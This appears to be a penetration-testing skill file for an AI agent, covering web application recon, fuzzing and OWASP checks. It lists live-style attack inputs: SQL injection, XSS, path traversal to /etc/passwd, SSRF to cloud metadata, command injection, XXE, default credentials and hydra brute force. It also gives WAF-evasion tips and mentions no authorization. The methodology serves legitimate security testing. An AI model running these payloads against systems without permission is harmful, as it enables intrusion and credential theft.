---
name: bb-web
description: |
  Comprehensive web application security testing for HTTP/HTTPS services.
  Includes directory fuzzing, vulnerability scanning, technology fingerprinting, OWASP Top 10 checks, and common exploit testing.
  Use this when a web service is discovered.
argument-hint: "<target-url> [--depth <1-3>] [--wordlist <path>] [--aggressive]"
allowed-tools:
  - Bash
  - Read
  - Write
  - WebFetch
  - Glob
  - Grep
  - TodoWrite
---

# Web Application Testing

## Overview
Comprehensive web application security testing including reconnaissance, vulnerability identification, and exploitation guidance following OWASP methodology.

## Phase 1: Technology Fingerprinting

### Identify Stack
```bash
# Whatweb for technology detection
whatweb -a 3 <URL>

# Header analysis
curl -sI <URL> | grep -i "server\|x-powered-by\|x-aspnet\|x-generator"

# Check for common CMS
curl -s <URL>/wp-login.php | head -5      # WordPress
curl -s <URL>/administrator/ | head -5     # Joomla
curl -s <URL>/admin/ | head -5            # Generic admin
curl -s <URL>/user/login | head -5         # Drupal
```

### Check Security Headers
```bash
curl -sI <URL> | grep -iE "x-frame|x-xss|x-content-type|content-security|strict-transport|permissions-policy|referrer-policy"
```

### SSL/TLS Analysis
```bash
# SSL scan
sslscan <TARGET>

# Or testssl
testssl.sh <URL>
```

## Phase 2: Directory Discovery

### Standard Fuzzing
```bash
# Gobuster with extensions
gobuster dir -u <URL> -w /usr/share/wordlists/dirb/common.txt \
    -x php,html,txt,bak,zip,tar.gz,config,xml,json,js,asp,aspx \
    -o web/gobuster.txt

# Feroxbuster recursive
feroxbuster -u <URL> -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
    -x php,html,txt,bak -d 2 -o web/ferox.txt
```

### API Discovery
```bash
# API endpoints
gobuster dir -u <URL>/api -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt

# Swagger/OpenAPI
curl -s <URL>/swagger.json
curl -s <URL>/api-docs
curl -s <URL>/openapi.json
curl -s <URL>/v1/api-docs
curl -s <URL>/v2/api-docs
```

### Sensitive Files
```bash
# Common sensitive paths
for path in .git/HEAD .env .env.backup wp-config.php web.config .htaccess server-status server-info phpinfo.php info.php .DS_Store backup.sql dump.sql database.sql; do
    code=$(curl -s -o /dev/null -w "%{http_code}" <URL>/$path)
    echo "$code - $path"
done
```

### Backup Files
```bash
# Common backup patterns
for ext in bak old orig backup ~ .save .swp; do
    curl -s -o /dev/null -w "%{http_code} - <URL>/index.php.$ext\n" <URL>/index.php.$ext
done
```

## Phase 3: Vulnerability Scanning

### Nikto
```bash
nikto -h <URL> -o web/nikto.txt
```

### Nuclei
```bash
nuclei -u <URL> -t cves/ -t vulnerabilities/ -t misconfiguration/ -o web/nuclei.txt
```

### Manual OWASP Checks

#### SQL Injection
```bash
# Test points
curl "<URL>/page?id=1'"
curl "<URL>/page?id=1 AND 1=1"
curl "<URL>/page?id=1 AND 1=2"
curl "<URL>/page?id=1 UNION SELECT 1,2,3--"

# Automated
sqlmap -u "<URL>/page?id=1" --batch --dbs
```

#### XSS
```bash
curl "<URL>/search?q=<script>alert(1)</script>"
curl "<URL>/search?q=\"><img src=x onerror=alert(1)>"
```

#### LFI/Path Traversal
```bash
curl "<URL>/page?file=../../../etc/passwd"
curl "<URL>/page?file=....//....//....//etc/passwd"
curl "<URL>/page?file=/etc/passwd%00"
```

#### SSRF
```bash
curl "<URL>/fetch?url=http://127.0.0.1"
curl "<URL>/fetch?url=http://169.254.169.254/latest/meta-data/"
```

#### SSTI (Server-Side Template Injection)
```
{{7*7}} → 49
${7*7} → 49
<%= 7*7 %> → 49
#{7*7} → 49
```

#### Command Injection
```
; id
| id
$(id)
`id`
%0aid
```

#### XXE
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
```

## Phase 4: Authentication Testing

### Default Credentials
Common pairs to try:
- admin:admin
- admin:password
- admin:admin123
- root:root
- test:test
- guest:guest

### Brute Force
```bash
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt \
    <TARGET> http-post-form "/login:username=^USER^&password=^PASS^:Invalid"
```

### Session Testing
```bash
# Check session cookies
curl -c cookies.txt -b cookies.txt <URL>/login -d "user=test&pass=test"

# Check for session fixation
for i in {1..5}; do
    curl -sI <URL>/login | grep -i "set-cookie"
done
```

## Phase 5: CMS-Specific Testing

### WordPress
```bash
wpscan --url <URL> -e vp,vt,u --api-token <TOKEN>
```

### Joomla
```bash
joomscan -u <URL>
```

### Drupal
```bash
droopescan scan drupal -u <URL>
```

## Phase 6: CORS / Headers Testing
```bash
# CORS misconfiguration
curl -sI -H "Origin: https://evil.com" <URL> | grep -i "access-control"

# Clickjacking
curl -sI <URL> | grep -i "x-frame-options"

# MIME sniffing
curl -sI <URL> | grep -i "x-content-type-options"
```

## Output Format

```markdown
# Web Testing Results: <URL>

## Technology Stack
| Component | Value |
|-----------|-------|
| Server | |
| Framework | |
| CMS | |
| Language | |

## Security Headers
| Header | Status | Value |
|--------|--------|-------|
| X-Frame-Options | ✓/✗ | |
| CSP | ✓/✗ | |
| HSTS | ✓/✗ | |

## Directories Found
| Path | Status | Size | Notes |
|------|--------|------|-------|

## Vulnerabilities Identified
### Critical
- [CVE or description]

### High
- [Issues]

### Medium
- [Issues]

### Low / Informational
- [Issues]

## Credentials Found
| Username | Password | Source |
|----------|----------|--------|
```

## Error Handling
- If blocked by WAF, try slower scanning
- If 403 on fuzzing, try different user-agent
- If rate limited, add delay between requests
